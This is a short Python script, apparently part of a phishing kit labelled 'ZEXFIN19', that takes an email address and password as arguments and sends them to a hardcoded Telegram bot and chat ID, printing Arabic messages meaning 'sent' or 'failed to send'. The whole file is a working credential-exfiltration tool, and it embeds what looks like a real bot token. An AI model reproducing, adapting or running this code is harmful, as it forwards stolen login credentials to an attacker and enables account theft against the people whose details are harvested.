#!/usr/bin/env python3
import requests
import sys

BOT_TOKEN = "8613311848:AAFZwQ4-gZmtLolb8LaZTeNxmaRI1FMd42M"
CHAT_ID = "8873489598"

def send_to_telegram(email, password):
    message = f"✅ ZEXFIN19:\n📧 {email}\n🔑 {password}"
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        r = requests.post(url, data={"chat_id": CHAT_ID, "text": message}, timeout=5)
        return r.status_code == 200
    except:
        return False

if __name__ == "__main__":
    if len(sys.argv) == 3:
        if send_to_telegram(sys.argv[1], sys.argv[2]):
            print("[+] ZEXFIN19 > تم الإرسال")
        else:
            print("[-] ZEXFIN19 > فشل الإرسال")
